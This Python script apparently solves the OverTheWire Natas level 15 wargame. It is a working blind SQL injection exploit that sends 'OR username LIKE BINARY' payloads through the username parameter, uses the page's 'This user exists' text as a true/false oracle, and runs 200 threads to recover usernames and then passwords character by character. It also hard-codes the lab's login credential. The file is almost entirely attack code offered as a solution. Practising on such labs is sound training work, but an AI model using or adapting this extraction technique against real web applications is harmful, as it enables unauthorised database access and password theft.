import requests
from bs4 import BeautifulSoup
import string
from itertools import product, compress
from multiprocessing.pool import ThreadPool

def fetch(payload):
    payload_quote = f'" {payload} -- '
    url = f'http://natas15.natas.labs.overthewire.org/'
    # url = f'http://natas15.natas.labs.overthewire.org/?username={payload_quote}'
    # url = f'http://natas15.natas.labs.overthewire.org/?username={payload}&debug=true'
    response = requests.get(
        url,
        auth=('natas15', 'SdqIqBsFcz3yotlNYErZSZwblkm0lrvx'),
        params={'username': payload_quote}
    )
    page = BeautifulSoup(response.content, 'lxml')
    return 'This user exists' in page.find(id='content').text

def search(payload_format):
    current = []
    result = []
    while True:
        filter = string.ascii_letters + string.digits
        if len(current) > 0:
            filter = [ ''.join(elem) for elem in product(current, filter) ]

        payloads = [ payload_format.format(c) for c in filter ]
        with ThreadPool(200) as pool:
            filter_list = pool.map(fetch, payloads)

        compressed = list(compress(filter, filter_list))

        if len(compressed) == 0:
            break

        current = compressed.copy()

        if len(result) > len(current):
            check_list = [ elem[:-1] for elem in current ]
            diff = list(set(result) - set(check_list))
            result = current.copy() + diff
        else:
            result = current.copy()

    return result

usernames = search("OR username LIKE BINARY '{}%'")
print(f'usernames = {', '.join([ '"' + u + '"' for u in usernames ])}')

for username in usernames:
    password = search("OR username='"+username+"' and password LIKE BINARY '{}%'")[0]
    print(f'password for `{username}` is `{password}`')
